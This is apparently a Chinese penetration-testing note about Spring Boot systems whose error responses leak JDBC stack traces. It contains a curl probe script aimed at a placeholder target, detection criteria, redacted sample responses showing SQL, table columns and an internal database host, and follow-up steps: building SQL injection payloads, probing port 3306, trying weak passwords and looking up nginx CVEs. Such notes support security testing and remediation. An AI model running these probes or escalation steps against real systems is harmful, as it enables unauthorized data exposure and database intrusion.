# Spring Boot 统一异常处理回显 JDBC 异常栈 —— 匿名读 SQL 与内网 DB 三元组

## 适用面
带统一 JSON 错误响应（`{"code":500,"message":"Internal Server Error","trace":"..."}`）的
Spring Boot + MyBatis/JDBC 系统。trace 字段未按环境裁剪，就会把底层异常 message
原样吐给客户端。本类系统前端常用 `app-type`/版本头控制路由，必须带。

## 复现脚本
```bash
#!/bin/bash
# 用法: T=https://TARGET bash spring_trace_leak.sh
# 可选: 本机代理会劫持时加 --noproxy '*'
T="${T:?set T=https://target}"
H=(-H 'Accept: application/json' -H 'content-type: application/json' -H 'app-type: 1')

probe(){  # $1=path
  echo "=== $1"
  curl -sk --http1.1 --max-time 20 "${H[@]}" "$T$1" \
    -w '\n[HTTP %{http_code} | %{size_download}B | %{content_type}]\n'
}

# A. 触发 bad SQL grammar: 拿到完整 SQL + 表列清单
probe /newapi/help/listAll
probe /newapi/notice/list
probe /newapi/notice/getById/1

# B. 常见同族候选（同类系统命名）
for p in /api/help/listAll /api/notice/list /api/notice/getById/1 \
         /system/notice/list /common/notice/list; do probe "$p"; done
```

## 判据
1. body 中 `trace` 出现 `org.springframework.jdbc.BadSqlGrammarException` /
   `java.sql.SQLException` / `com.mysql.cj.jdbc.exceptions.*` / `org.apache.ibatis.*`；
2. trace 里含完整语句：`bad SQL grammar [SELECT ... ]` —— 拼接写法、库名、表名全露；
3. trace 里含 `Table '<db>.<table>' columns: c1, c2, ...` —— 直接拿到全列名；
4. trace 里含 `Communications link failure` + `host=..., database=..., user=...` ——
   内网/云上 MySQL 地址、端口、库名、DB 账号一次到手（通常不含口令）；
5. 同一个 JSON 里可能还有 `_server: nginx/x.y.z` —— 反代版本指纹。

**关键：HTTP 状态是 200，业务错误在 body 的 `code: 500`。** 只看状态码会漏掉。

## 本靶实测回显（原文）
```
GET /newapi/help/listAll
Accept: application/json
content-type: application/json
app-type: 1

HTTP/1.1 200  content-type: application/json  content-length: 328
{"code":500,"message":"Internal Server Error","trace":"org.springframework.jdbc.BadSqlGrammarException: StatementCallback; bad SQL grammar [SELECT * FROM notice WHERE id = '1']; Table '<db>.notice' columns: notice_id, notice_title, notice_content, status, create_time","timestamp":...,"_server":"nginx/1.25.4"}
```
```
GET /newapi/notice/list   （同样的头）
HTTP/1.1 200  content-length: 256
{"code":500,"message":"Internal Server Error","trace":"com.mysql.cj.jdbc.exceptions.CommunicationsException: Communications link failure\n  host=<internal-db-ip>:3306, database=<db>, user=<db-user>","timestamp":...,"_server":"nginx/1.25.4"}
```
（真实库名/账号/内网 IP 见 verified_note 与 finding 记录，正文不重复落库。）

## 拿到之后
- 表列名 → 直接用于构造参数名、猜测 DTO 字段、SQL 注入 payload；
- 库名 + DB 账号 → 若 3306 可达则做只读握手探测与弱口令定向尝试（先取握手版本，别瞎跑字典）；
- `_server` 版本 → 查对应 nginx CVE；
- 同一 trace 里的包名（如 `com.xxx.admin`）→ 反查厂商与同类产品漏洞。

## 常见失败
- 缺少 `app-type: 1`（或目标要求其它 app 头）→ 返回 SPA 首页 / 401 / 网关错误，不是"没有泄露"；
- 大小写写错（Java 路由区分大小写）；
- 本机代理劫持，响应是代理页 → 加 `--noproxy '*'`；
- 目标已关 trace → 仍检查 message 里是否残留 SQL 片段或表名。